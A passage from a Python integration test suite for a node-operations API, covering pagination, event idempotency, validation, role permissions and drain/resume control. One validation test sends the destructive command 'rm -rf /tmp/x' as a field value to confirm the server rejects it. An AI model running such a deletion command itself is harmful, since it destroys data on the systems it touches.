        ]
        for operation_id, kind, created in seeded:
            await _seed_operation(dsn, "node-op-5", operation_id, kind=kind, created_at=created)

        live = await _register(api, token, "node-op-5")
        assert live.status == 201, live.raw
        newest = live.data["operation_id"]

        first = await api.get("/nodes/node-op-5/operations?page=1&size=2", token=token)
        assert first.status == 200, first.raw
        assert set(first.data) >= {"items", "total", "page", "size"}
        assert first.data["total"] == 6, first.data
        assert first.data["page"] == 1
        assert first.data["size"] == 2
        assert [it["operation_id"] for it in first.data["items"]] == [newest, "op-old-5"]

        second = await api.get("/nodes/node-op-5/operations?page=2&size=2", token=token)
        assert second.status == 200, second.raw
        assert [it["operation_id"] for it in second.data["items"]] == ["op-old-4", "op-old-3"]

        third = await api.get("/nodes/node-op-5/operations?page=3&size=2", token=token)
        assert [it["operation_id"] for it in third.data["items"]] == ["op-old-2", "op-old-1"]

        # 越界页：空 items，total 仍为 6（不虚报）
        beyond = await api.get("/nodes/node-op-5/operations?page=9&size=2", token=token)
        assert beyond.status == 200, beyond.raw
        assert beyond.data["items"] == []
        assert beyond.data["total"] == 6

        # size 超上限按 100 夹取（契约 §9.13.1「size≤100」+ §4「夹取上限不报 400」）
        clamped = await api.get("/nodes/node-op-5/operations?size=500", token=token)
        assert clamped.status == 200, clamped.raw
        assert clamped.data["size"] == 100, clamped.data

        # state / kind 过滤
        only_uninstall = await api.get(
            "/nodes/node-op-5/operations?kind=uninstall", token=token
        )
        assert only_uninstall.status == 200, only_uninstall.raw
        assert only_uninstall.data["total"] == 1
        assert only_uninstall.data["items"][0]["operation_id"] == "op-old-2"

        only_done = await api.get("/nodes/node-op-5/operations?state=succeeded", token=token)
        assert only_done.data["total"] == 5, only_done.data
        only_active = await api.get(
            "/nodes/node-op-5/operations?state=awaiting_report", token=token
        )
        assert only_active.data["total"] == 1, only_active.data

        # from/to 时间过滤（时间串含空格，必须 urlencode，否则 tornado 在解析 URL 前就 400）
        window_query = urlencode(
            {
                "from": timeutil.fmt(base - timedelta(minutes=3, seconds=30)),
                "to": timeutil.fmt(base - timedelta(minutes=1, seconds=30)),
            }
        )
        windowed = await api.get(f"/nodes/node-op-5/operations?{window_query}", token=token)
        assert windowed.status == 200, windowed.raw
        assert [it["operation_id"] for it in windowed.data["items"]] == ["op-old-4", "op-old-3"]

        # 非法过滤值 → 400 common.bad_param（不是 500）
        bad = await api.get("/nodes/node-op-5/operations?state=nope", token=token)
        assert bad.status == 400, bad.raw

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 3. 详情
# --------------------------------------------------------------------------- #
def test_operation_detail_steps_and_no_inference(api_db, monkeypatch):
    """详情 `steps[]` 由事件派生；无报告时不推断开始/失败/成功。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-6")
        created = await _register(api, token, "node-op-6")
        assert created.status == 201, created.raw
        operation_id = created.data["operation_id"]

        # 没有任何报告时：状态停留在 awaiting_report，时间未知一律 null，steps 为空
        fresh = await api.get(f"/nodes/node-op-6/operations/{operation_id}", token=token)
        assert fresh.status == 200, fresh.raw
        assert set(fresh.data) >= DETAIL_KEYS, fresh.data
        assert fresh.data["state"] == "awaiting_report"
        assert fresh.data["revision"] == 1
        assert fresh.data["last_received_at"] is None
        assert fresh.data["updated_at"] == fresh.data["created_at"], fresh.data
        assert fresh.data["steps"] == []

        # 一条步骤级 running 事件：操作整体只承认「已开始」，不给成功/失败结论
        running = await _post_event(
            api, token, "node-op-6", operation_id,
            _event_body(step_id="worker-install", status="running"),
        )
        assert running.status == 202, running.raw
        assert running.data["state"] == "running", running.data
        assert running.data["revision"] == 2, running.data

        mid = await api.get(f"/nodes/node-op-6/operations/{operation_id}", token=token)
        assert mid.status == 200, mid.raw
        assert mid.data["state"] == "running"
        assert mid.data["last_received_at"], mid.data
        assert len(mid.data["steps"]) == 1, mid.data
        step = mid.data["steps"][0]
        assert set(step) == STEP_KEYS, step
        assert step["step_id"] == "worker-install"
        assert step["status"] == "running"
        assert step["started_at"], step
        assert step["finished_at"] is None, step
        # 事件表没有 component/action/result 列 → 如实回 null，不编造
        assert step["component"] is None
        assert step["action"] is None
        assert step["result"] is None

        # 步骤级失败：只改该步骤状态，整条操作仍不结（不推断整体失败）
        failed = await _post_event(
            api, token, "node-op-6", operation_id,
            _event_body(
                step_id="worker-install",
                status="failed",
                safe_error_code="node.install_failed",
                safe_error_message="worker 安装失败",
            ),
        )
        assert failed.status == 202, failed.raw
        assert failed.data["state"] == "running", failed.data

        after_fail = await api.get(f"/nodes/node-op-6/operations/{operation_id}", token=token)
        step = after_fail.data["steps"][0]
        assert step["status"] == "failed"
        assert step["finished_at"], step
        assert step["safe_error_code"] == "node.install_failed"
        assert step["safe_error_message"] == "worker 安装失败"

        # 「操作整体」事件（step_id 为空）才推进整体状态
        whole = await _post_event(
            api, token, "node-op-6", operation_id,
            _event_body(step_id=None, status="failed", safe_error_code="node.install_failed"),
        )
        assert whole.status == 202, whole.raw
        assert whole.data["state"] == "failed", whole.data

        final = await api.get(f"/nodes/node-op-6/operations/{operation_id}", token=token)
        assert final.data["state"] == "failed"
        assert final.data["revision"] == 4, final.data
        assert final.data["steps"][0]["status"] == "failed"

    _run(api_db, monkeypatch, scenario)


def test_operation_detail_path_mismatch_not_found(api_db, monkeypatch):
    """操作不属于该 node（或不存在）→ 404 `node.operation_not_found`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-7a")
        await _seed_node(dsn, "node-op-7b")
        created = await _register(api, token, "node-op-7a")
        assert created.status == 201, created.raw
        operation_id = created.data["operation_id"]

        # 换节点取同一条操作 → 404，且不借状态码泄露「别的节点上有这个操作号」
        mismatch = await api.get(f"/nodes/node-op-7b/operations/{operation_id}", token=token)
        assert mismatch.status == 404, mismatch.raw
        assert mismatch.err == "node.operation_not_found", mismatch.raw

        ghost = await api.get(f"/nodes/node-op-7a/operations/{_op_id()}", token=token)
        assert ghost.status == 404, ghost.raw
        assert ghost.err == "node.operation_not_found", ghost.raw

        # 事件端点同样按「路径 + 归属」判定
        mismatch_events = await api.get(
            f"/nodes/node-op-7b/operations/{operation_id}/events", token=token
        )
        assert mismatch_events.status == 404, mismatch_events.raw
        assert mismatch_events.err == "node.operation_not_found", mismatch_events.raw

        # 给不属于该节点的操作补报事件也 404
        cross = await _post_event(
            api, token, "node-op-7b", operation_id, _event_body(step_id=None)
        )
        assert cross.status == 404, cross.raw
        assert cross.err == "node.operation_not_found", cross.raw

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 4/5. 事件
# --------------------------------------------------------------------------- #
def test_record_event_and_idempotency(api_db, monkeypatch):
    """202 回执字段、同 event_id 幂等、异内容 409、同事务推进 revision。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-8")
        created = await _register(api, token, "node-op-8")
        operation_id = created.data["operation_id"]

        event_id = _event_id()
        body = _event_body(event_id=event_id, step_id="nats-install", status="running")

        first = await _post_event(api, token, "node-op-8", operation_id, body)
        assert first.status == 202, first.raw
        assert set(first.data) >= {
            "operation_id", "event_id", "event_seq", "received_at", "state", "revision",
        }, first.data
        assert first.data["operation_id"] == operation_id
        assert first.data["event_id"] == event_id
        assert first.data["event_seq"] == 1
        assert first.data["received_at"], first.data
        assert first.data["state"] == "running"
        assert first.data["revision"] == 2

        # 同 key 同内容重放：幂等层直接回执，不产生第二行，也不重算 event_seq
        # （请求体必须逐字节相同：occurred_at 固定传入，不靠 now() 现取）
        replay_key = _key()
        replay_body = _event_body(
            event_id=_event_id(), step_id="worker-config", status="running",
            occurred_at="2026-05-01 10:00:00",
        )
        a = await _post_event(api, token, "node-op-8", operation_id, replay_body, key=replay_key)
        assert a.status == 202, a.raw
        b = await _post_event(api, token, "node-op-8", operation_id, replay_body, key=replay_key)
        assert b.status == 202, b.raw
        assert b.data["event_seq"] == a.data["event_seq"]
        assert b.data["received_at"] == a.data["received_at"]

        # 同 event_id 同内容但新 key：服务层幂等，回原 event_seq / received_at
        again = await _post_event(api, token, "node-op-8", operation_id, body)
        assert again.status == 202, again.raw
        assert again.data["event_seq"] == 1
        assert again.data["received_at"] == first.data["received_at"]

        # 同 event_id 异内容 → 409
        clash = await _post_event(
            api, token, "node-op-8", operation_id,
            _event_body(event_id=event_id, step_id="nats-install", status="succeeded"),
        )
        assert clash.status == 409, clash.raw
        assert clash.err == "node.operation_conflict", clash.raw

        # 事件与操作状态同事务：事件行 + 操作 revision 都在
        rows = await _fetch_all(
            dsn, "SELECT id FROM dfc_node_operation_event WHERE operation_id = %s ORDER BY id",
            (operation_id,),
        )
        assert len(rows) == 2, rows
        op = await _fetch_one(
            dsn, "SELECT revision FROM dfc_node_operation WHERE id = %s", (operation_id,)
        )
        assert int(op["revision"]) == 3, op

        # 音信事件不推进节点心跳/采样（契约 §9.13.1 逐字）
        node = await _fetch_one(dsn, "SELECT * FROM dfc_node WHERE id = 'node-op-8'")
        assert node["heartbeat_at"] is None
        assert node["sampled_at"] is None

    _run(api_db, monkeypatch, scenario)


def test_record_event_rejects_invalid_and_oversized(api_db, monkeypatch):
    """字段非法 / 超 16KiB → 400 `node.operation_invalid`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-9")
        created = await _register(api, token, "node-op-9")
        operation_id = created.data["operation_id"]

        bad_status = await _post_event(
            api, token, "node-op-9", operation_id, _event_body(status="waiting")
        )
        assert bad_status.status == 400, bad_status.raw
        assert bad_status.err == "node.operation_invalid", bad_status.raw

        missing_id = await _post_event(
            api, token, "node-op-9", operation_id,
            {"status": "running", "occurred_at": timeutil.fmt()},
        )
        assert missing_id.status == 400, missing_id.raw
        assert missing_id.err == "node.operation_invalid", missing_id.raw

        not_uuid = await _post_event(
            api, token, "node-op-9", operation_id,
            _event_body(event_id="evt-1", status="running"),
        )
        assert not_uuid.status == 400, not_uuid.raw
        assert not_uuid.err == "node.operation_invalid", not_uuid.raw

        missing_time = await _post_event(
            api, token, "node-op-9", operation_id,
            {"event_id": _event_id(), "status": "running"},
        )
        assert missing_time.status == 400, missing_time.raw
        assert missing_time.err == "node.operation_invalid", missing_time.raw

        bad_time = await _post_event(
            api, token, "node-op-9", operation_id,
            _event_body(occurred_at="不是时间"),
        )
        assert bad_time.status == 400, bad_time.raw
        assert bad_time.err == "node.operation_invalid", bad_time.raw

        # 「不收凭据、任意命令输出或客户数据」
        forbidden = await _post_event(
            api, token, "node-op-9", operation_id, _event_body(command="rm -rf /tmp/x")
        )
        assert forbidden.status == 400, forbidden.raw
        assert forbidden.err == "node.operation_invalid", forbidden.raw

        # finished_at 早于 started_at
        backwards = await _post_event(
            api, token, "node-op-9", operation_id,
            _event_body(
                status="succeeded",
                started_at="2026-05-01 10:00:00",
                finished_at="2026-05-01 09:00:00",
            ),
        )
        assert backwards.status == 400, backwards.raw
        assert backwards.err == "node.operation_invalid", backwards.raw

        # 单请求 > 16KiB → 400（契约指定 node.operation_invalid，不是通用 413）
        oversized = await _post_event(
            api, token, "node-op-9", operation_id,
            _event_body(step_id="worker", result="x" * (17 * 1024)),
        )
        assert oversized.status == 400, oversized.raw
        assert oversized.err == "node.operation_invalid", oversized.raw

        # 登记请求的字段非法同样是 400
        # `deploy` 已被 `install` 取代（架构 :1460），这里用同样不在闭集里的名字
        bad_kind = await _register(api, token, "node-op-9", kind="etcd")
        assert bad_kind.status == 400, bad_kind.raw
        assert bad_kind.err == "node.operation_invalid", bad_kind.raw

        bad_components = await _register(api, token, "node-op-9", components=["etcd"])
        assert bad_components.status == 400, bad_components.raw
        assert bad_components.err == "node.operation_invalid", bad_components.raw

        # 一条事件都没有落库
        rows = await _fetch_all(
            dsn, "SELECT id FROM dfc_node_operation_event WHERE operation_id = %s",
            (operation_id,),
        )
        assert rows == [], rows

    _run(api_db, monkeypatch, scenario)


def test_list_events_after_seq_paging(api_db, monkeypatch):
    """`{items,next_after_seq}`，按服务器 event_seq 升序分页，`limit ≤ 100`。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-op-10")
        created = await _register(api, token, "node-op-10")
        operation_id = created.data["operation_id"]

        marked = []
        for index, step in enumerate(("worker-install", "nats-install", "worker-config")):
            resp = await _post_event(
                api, token, "node-op-10", operation_id,
                _event_body(step_id=step, status="running"),
            )
            assert resp.status == 202, resp.raw
            marked.append((resp.data["event_id"], resp.data["event_seq"]))
        assert [seq for _, seq in marked] == [1, 2, 3], marked

        first = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events?limit=2", token=token
        )
        assert first.status == 200, first.raw
        assert set(first.data) >= {"items", "next_after_seq"}, first.data
        assert [it["event_seq"] for it in first.data["items"]] == [1, 2]
        assert [it["event_id"] for it in first.data["items"]] == [marked[0][0], marked[1][0]]
        assert first.data["next_after_seq"] == 2

        second = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events"
            f"?after_seq={first.data['next_after_seq']}&limit=2",
            token=token,
        )
        assert second.status == 200, second.raw
        assert [it["event_seq"] for it in second.data["items"]] == [3]
        assert second.data["next_after_seq"] == 3

        empty = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events?after_seq=3", token=token
        )
        assert empty.status == 200, empty.raw
        assert empty.data["items"] == []
        assert empty.data["next_after_seq"] == 3

        # 每项字段：event_id / step_id / status / occurred_at / received_at / delayed
        item = first.data["items"][0]
        assert set(item) >= {
            "event_seq", "event_id", "step_id", "status", "occurred_at", "received_at", "delayed",
        }, item
        assert item["step_id"] == "worker-install"
        assert item["status"] == "running"
        assert item["occurred_at"] and item["received_at"]
        assert item["delayed"] is False, item  # 即时上报

        # 补报：本机发生时间比接收时间早很多 → delayed=True，且 occurred_at 保留本地时间
        late = await _post_event(
            api, token, "node-op-10", operation_id,
            _event_body(
                step_id="nats-install",
                status="succeeded",
                occurred_at=timeutil.fmt(timeutil.utcnow() - timedelta(hours=2)),
            ),
        )
        assert late.status == 202, late.raw
        tail = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events?after_seq=3", token=token
        )
        assert tail.data["items"][0]["delayed"] is True, tail.data
        assert tail.data["items"][0]["occurred_at"] < tail.data["items"][0]["received_at"]

        bad_limit = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events?limit=0", token=token
        )
        assert bad_limit.status == 400, bad_limit.raw

        clamped = await api.get(
            f"/nodes/node-op-10/operations/{operation_id}/events?limit=9999", token=token
        )
        assert clamped.status == 200, clamped.raw

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 权限（N-W+S 写 / O 只读）
# --------------------------------------------------------------------------- #
def test_permissions_write_vs_read(api_db, monkeypatch):
    """写=节点维护 full + super；读=仅 super/auditor；普通用户两边都进不去。"""

    async def scenario(api, dsn):
        admin = await api.ready_token()
        await _seed_node(dsn, "node-op-11")
        created = await _register(api, admin, "node-op-11")
        assert created.status == 201, created.raw

        normal_resp = await api.create_user(
            admin, "opsnormal", role="normal", password="DfcNormal#2026"
        )
        assert normal_resp.status == 201, normal_resp.raw
        normal = await api.login_token("opsnormal", "DfcNormal#2026")

        denied = await _register(api, normal, "node-op-11")
        assert denied.status == 403, denied.raw
        assert denied.err == "auth.forbidden", denied.raw

        denied_read = await api.get("/nodes/node-op-11/operations", token=normal)
        assert denied_read.status == 403, denied_read.raw
        assert denied_read.err == "auth.forbidden", denied_read.raw

        denied_detail = await api.get(
            f"/nodes/node-op-11/operations/{created.data['operation_id']}", token=normal
        )
        assert denied_detail.status == 403, denied_detail.raw

        denied_event = await _post_event(
            api, normal, "node-op-11", created.data["operation_id"], _event_body(step_id=None)
        )
        assert denied_event.status == 403, denied_event.raw

        # 读侧 = `node` 模块 + 内置角色 super/auditor（`assert_ops_read`）。新权限模型下
        # auditor 只有 audit 布尔、没有 node 模块（架构 :2569），因此在**模块门**就先 403；
        # normal 有 node 模块但仍被角色门挡下 —— 两条 403 路径都保留断言。
        auditor_resp = await api.create_user(
            admin, "opsauditor", role="auditor", password="DfcAudit#2026"
        )
        assert auditor_resp.status == 201, auditor_resp.raw
        auditor = await api.login_token("opsauditor", "DfcAudit#2026")

        auditor_list = await api.get("/nodes/node-op-11/operations", token=auditor)
        assert auditor_list.status == 403, auditor_list.raw
        assert auditor_list.err == "auth.forbidden", auditor_list.raw
        assert auditor_list.data["module_id"] == "node", auditor_list.data

        auditor_detail = await api.get(
            f"/nodes/node-op-11/operations/{created.data['operation_id']}", token=auditor
        )
        assert auditor_detail.status == 403, auditor_detail.raw

        auditor_write = await _register(api, auditor, "node-op-11", kind="uninstall")
        assert auditor_write.status == 403, auditor_write.raw
        assert auditor_write.err == "auth.forbidden", auditor_write.raw

        # 正例：super（唯一同时有 node 模块与内置角色的账号）能读清单与详情
        super_list = await api.get("/nodes/node-op-11/operations", token=admin)
        assert super_list.status == 200, super_list.raw
        assert super_list.data["total"] == 1, super_list.data
        super_detail = await api.get(
            f"/nodes/node-op-11/operations/{created.data['operation_id']}", token=admin
        )
        assert super_detail.status == 200, super_detail.raw

        # normal 的 403 来自角色门而不是模块门：报错体里没有 `module_id`
        assert not (denied_read.data or {}).get("module_id"), denied_read.data

    _run(api_db, monkeypatch, scenario)


def test_events_do_not_touch_heartbeat_or_lease(api_db, monkeypatch):
    """进度补报不推进节点心跳/采样，也不动任务 lease（契约 §9.13.1 逐字）。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        heartbeat = timeutil.utcnow() - timedelta(hours=1)
        sampled = timeutil.utcnow() - timedelta(hours=1)
        await _seed_node(dsn, "node-op-12", heartbeat_at=heartbeat, sampled_at=sampled)

        created = await _register(api, token, "node-op-12")
        assert created.status == 201, created.raw
        operation_id = created.data["operation_id"]

        for step in ("worker-install", "nats-install"):
            resp = await _post_event(
                api, token, "node-op-12", operation_id,
                _event_body(step_id=step, status="running"),
            )
            assert resp.status == 202, resp.raw

        node = await _fetch_one(dsn, "SELECT * FROM dfc_node WHERE id = 'node-op-12'")
        assert node["heartbeat_at"] == heartbeat, node
        assert node["sampled_at"] == sampled, node
        assert int(node["running"]) == 0
        assert int(node["quota"]) == 1

        # 也没有任何 lease / 预留被写
        leases = await _fetch_all(
            dsn, "SELECT count(*) AS c FROM dfc_stage_node_reservation WHERE node_id = 'node-op-12'"
        )
        assert int(leases[0]["c"]) == 0

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 6. 排空（drain）：202 + 持久控制回执 + 同事务置 draining
# --------------------------------------------------------------------------- #
def test_drain_operation_disables_scheduling(api_db, monkeypatch):
    """drain → 202；节点同事务变 draining/禁用调度/`control_revision+1`，回执持久。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-drain-1", heartbeat_at=None, sampled_at=None)
        before = await _node_row(dsn, "node-drain-1")
        assert int(before["control_revision"]) == 1, before
        assert before["scheduling_disabled"] is False, before
        assert before["active_drain_operation_id"] is None, before

        resp = await _drain(api, token, "node-drain-1", expected=1)
        assert resp.status == 202, resp.raw
        data = resp.data
        assert set(data) == CONTROL_KEYS, data
        operation_id = data["operation_id"]
        assert data["node_id"] == "node-drain-1"
        assert data["kind"] == "drain"
        # 排空是控制意图：创建即 running，本 API 不宣布完成（没有 finished_at）
        assert data["state"] == "running"
        assert data["revision"] == 1
        assert data["control_revision"] == 2
        assert data["scheduling_disabled"] is True
        assert data["drain_operation_id"] == operation_id
        # 「本机自动拉起已持久停用」无持久事实可查 → 恒 false，并把原因列出来
        assert data["safe_to_stop"] is False
        assert isinstance(data["blocked_reasons"], list), data
        assert data["blocked_reasons"], "未排空/未验证原因必须列出，不能是空数组"
        codes = {item["code"] for item in data["blocked_reasons"]}
        assert "auto_start_not_persisted_disabled" in codes, codes
        assert data["events_url"] == (
            f"/api/v1/nodes/node-drain-1/operations/{operation_id}/events"
        )

        node = await _node_row(dsn, "node-drain-1")
        assert node["status"] == "draining", node
        assert node["scheduling_disabled"] is True, node
        assert node["active_drain_operation_id"] == operation_id, node
        assert int(node["control_revision"]) == 2, node
        # 不派发 OS 命令：心跳/采样/任务计数一行都没动
        assert node["heartbeat_at"] is None
        assert node["sampled_at"] is None
        assert int(node["running"]) == 0

        op = await _fetch_one(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (operation_id,)
        )
        assert op is not None
        assert op["kind"] == "drain"
        assert op["state"] == "running"
        assert op["started_at"] is not None
        assert op["finished_at"] is None
        assert int(op["expected_control_revision"]) == 1, op
        # drain 行自身不引用更早的排空（`active_drain_operation_id` 指向它）
        assert op["drain_operation_id"] is None
        assert op["safe_to_stop"] is False
        assert isinstance(op["blocked_reasons"], list), op

        # 控制回执创建时固定：就是创建响应里的控制事实
        receipt = op["control_receipt"]
        assert isinstance(receipt, dict), receipt
        assert receipt["operation_id"] == operation_id
        assert receipt["kind"] == "drain"
        assert receipt["control_revision"] == 2
        assert receipt["scheduling_disabled"] is True
        assert receipt["drain_operation_id"] == operation_id
        assert receipt["safe_to_stop"] is False
        assert receipt["blocked_reasons"] == data["blocked_reasons"]

        audits = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("提交节点排空操作",)
        )
        assert len(audits) == 1, audits

    _run(api_db, monkeypatch, scenario)


def test_drain_stale_control_revision_conflicts(api_db, monkeypatch):
    """基线 control_revision 不符 → 409 `node.control_conflict`，且不带部分写入。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-drain-2")
        operation_id = _op_id()

        resp = await _drain(
            api, token, "node-drain-2", expected=99, operation_id=operation_id
        )
        assert resp.status == 409, resp.raw
        assert resp.err == "node.control_conflict", resp.raw

        # 失败不部分清/改门禁：节点控制列原样
        node = await _node_row(dsn, "node-drain-2")
        assert node["status"] == "online", node
        assert node["scheduling_disabled"] is False, node
        assert node["active_drain_operation_id"] is None, node
        assert int(node["control_revision"]) == 1, node
        # 也没有留下操作行与审计
        assert (
            await _fetch_one(
                dsn, "SELECT id FROM dfc_node_operation WHERE id = %s", (operation_id,)
            )
            is None
        )
        assert (
            await _fetch_all(dsn, "SELECT * FROM dfc_audit WHERE action LIKE '提交节点%%'")
            == []
        )

    _run(api_db, monkeypatch, scenario)


def test_drain_blocks_new_reservation(api_db, monkeypatch):
    """drain 后同一节点借不到新配额（准入被 `status='draining'` 挡住）。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-drain-3")
        await _execute(
            dsn,
            "UPDATE dfc_node SET quota_revision = 1, quota = 2 WHERE id = %s",
            ("node-drain-3",),
        )
        execution_id = f"exec-drain-{uuid.uuid4().hex[:8]}"
        await _seed_execution(dsn, execution_id)

        db = Database(dsn, name="dfc-test-op-reserve", min_size=1, max_size=2)
        await db.open()
        try:
            before = await _reserve_stage(
                db,
                execution_id=execution_id,
                node_ids=["node-drain-3"],
                stage_id="stage_before",
                slots=1,
            )
            assert before.ok is True, before.reason

            drained = await _drain(api, token, "node-drain-3", expected=1)
            assert drained.status == 202, drained.raw

            after = await _reserve_stage(
                db,
                execution_id=execution_id,
                node_ids=["node-drain-3"],
                stage_id="stage_after",
                slots=1,
            )
            assert after.ok is False, after
            assert after.reason == "node-not-online:node-drain-3", after.reason
        finally:
            await db.close()

    _run(api_db, monkeypatch, scenario)


# --------------------------------------------------------------------------- #
# 7. 恢复（resume）：200 + 原子清门禁
# --------------------------------------------------------------------------- #
def test_resume_operation_clears_gate(api_db, monkeypatch):
    """resume → 200；同事务清调度禁用/排空指向、`control_revision+1`、置 online。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        # D-177 定稿：心跳可确认 → 直接回 online；不可确认 → 只退到 pending
        #（门禁不满不等于拒绝恢复，原因码进回执 `blocked_reasons`）。
        await _seed_node(dsn, "node-resume-1", heartbeat_at=timeutil.now())
        await _execute(
            dsn,
            "UPDATE dfc_node SET quota_revision = 1, quota = 2 WHERE id = %s",
            ("node-resume-1",),
        )
        execution_id = f"exec-resume-{uuid.uuid4().hex[:8]}"
        await _seed_execution(dsn, execution_id)

        drained = await _drain(api, token, "node-resume-1", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]
        assert drained.data["control_revision"] == 2

        resp = await _resume(
            api, token, "node-resume-1", expected=2, drain_operation_id=drain_id
        )
        assert resp.status == 200, resp.raw
        data = resp.data
        assert set(data) == CONTROL_KEYS, data
        operation_id = data["operation_id"]
        assert data["kind"] == "resume"
        # 恢复是原子的：创建即完成
        assert data["state"] == "succeeded"
        assert data["control_revision"] == 3
        assert data["scheduling_disabled"] is False
        assert data["drain_operation_id"] is None
        assert data["safe_to_stop"] is False
        assert data["blocked_reasons"] == []

        node = await _node_row(dsn, "node-resume-1")
        assert node["status"] == "online", node
        assert node["scheduling_disabled"] is False, node
        assert node["active_drain_operation_id"] is None, node
        assert int(node["control_revision"]) == 3, node

        # 旧 drain 与控制回执保留（不因恢复被改写）
        drain_row = await _fetch_one(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (drain_id,)
        )
        assert drain_row["state"] == "running", drain_row
        assert drain_row["control_receipt"]["scheduling_disabled"] is True
        resume_row = await _fetch_one(
            dsn, "SELECT * FROM dfc_node_operation WHERE id = %s", (operation_id,)
        )
        assert resume_row["state"] == "succeeded"
        assert resume_row["finished_at"] is not None
        assert resume_row["drain_operation_id"] == drain_id
        assert int(resume_row["expected_control_revision"]) == 2

        # 恢复只开放准入：同一节点又能借到配额
        db = Database(dsn, name="dfc-test-op-resume", min_size=1, max_size=2)
        await db.open()
        try:
            after = await _reserve_stage(
                db,
                execution_id=execution_id,
                node_ids=["node-resume-1"],
                stage_id="stage_resumed",
                slots=1,
            )
            assert after.ok is True, after.reason
        finally:
            await db.close()

        audits = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("提交节点恢复操作",)
        )
        assert len(audits) == 1, audits

    _run(api_db, monkeypatch, scenario)


def test_resume_wrong_drain_conflicts(api_db, monkeypatch):
    """resume 引用的 drain 不是当前 `active_drain_operation_id` → 409，门禁不动。"""

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-resume-2")

        drained = await _drain(api, token, "node-resume-2", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]

        wrong = await _resume(
            api, token, "node-resume-2", expected=2, drain_operation_id=_op_id()
        )
        assert wrong.status == 409, wrong.raw
        assert wrong.err == "node.control_conflict", wrong.raw

        # 失败不部分清门禁
        node = await _node_row(dsn, "node-resume-2")
        assert node["status"] == "draining", node
        assert node["scheduling_disabled"] is True, node
        assert node["active_drain_operation_id"] == drain_id, node
        assert int(node["control_revision"]) == 2, node

        # 基线过期同样 409
        stale = await _resume(
            api, token, "node-resume-2", expected=1, drain_operation_id=drain_id
        )
        assert stale.status == 409, stale.raw
        assert stale.err == "node.control_conflict", stale.raw

        # 控制类冲突一律零写入：既不改门禁，也不留 resume 行、不推进控制修订
        resume_rows = await _fetch_all(
            dsn, "SELECT * FROM dfc_node_operation WHERE kind = %s", ("resume",)
        )
        assert resume_rows == [], resume_rows
        node = await _node_row(dsn, "node-resume-2")
        assert node["status"] == "draining", node
        assert node["scheduling_disabled"] is True, node
        assert node["active_drain_operation_id"] == drain_id, node
        assert int(node["control_revision"]) == 2, node

    _run(api_db, monkeypatch, scenario)


def test_resume_blocked_by_unresolved_maintenance_conflicts(api_db, monkeypatch):
    """控制类冲突（D-177 卡面）：节点还有未结维护操作时，resume 仍 409 且零写入。

    设计 A.1.6.1「无未结束冲突维护」才可恢复：install/stop/uninstall 停在
    awaiting_report/running/unknown 时一律挡住恢复。这类是**控制冲突**，不是门禁不满，
    所以既不退 pending，也不清门禁、不增 control_revision、不写 resume 操作行。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        node_id = "node-resume-7"
        await _seed_node(dsn, node_id)
        drained = await _drain(api, token, node_id, expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]
        # 未结的 OS 维护操作（install 停在 running），与 drain 行共存（
        # uq_node_active_operation 只约束 install/stop/uninstall）。
        await _seed_operation(dsn, node_id, _op_id(), kind="install", state="running")

        blocked = await _resume(api, token, node_id, expected=2, drain_operation_id=drain_id)
        assert blocked.status == 409, blocked.raw
        assert blocked.err == "node.control_conflict", blocked.raw

        node = await _node_row(dsn, node_id)
        assert node is not None
        assert node["status"] == "draining"
        assert node["scheduling_disabled"] is True
        assert node["active_drain_operation_id"] == drain_id
        assert int(node["control_revision"]) == 2
        resume_rows = await _fetch_all(
            dsn, "SELECT * FROM dfc_node_operation WHERE kind = %s", ("resume",)
        )
        assert resume_rows == []
        # 审计也不许出现「提交节点恢复操作」。
        audit_rows = await _fetch_all(
            dsn, "SELECT * FROM dfc_audit WHERE action = %s", ("提交节点恢复操作",)
        )
        assert audit_rows == []

    _run(api_db, monkeypatch, scenario)


def test_resume_without_heartbeat_parks_node_pending(api_db, monkeypatch):
    """D-177 定稿：心跳一次都没有 → **200 但只退到 pending**，原因码进回执。

    设计侧定稿（`docs/impl/文档与实现差异.md:24`）：resume 不直接设为 online；
    身份/独立心跳/健康门禁没全满足时不得报错，而是同事务把节点退回 `pending`
    （不接任务、不会被派活），门禁照常清、`control_revision` 照常 +1。
    `pending → online` 由 `identity._advance_node_sample` 在齐备的合法上报里完成。
    """

    async def scenario(api, dsn):
        token = await api.ready_token()
        await _seed_node(dsn, "node-resume-3", status="pending")
        drained = await _drain(api, token, "node-resume-3", expected=1)
        assert drained.status == 202, drained.raw
        drain_id = drained.data["operation_id"]
        assert drained.data["control_revision"] == 2

        resp = await _resume(
            api, token, "node-resume-3", expected=2, drain_operation_id=drain_id
        )
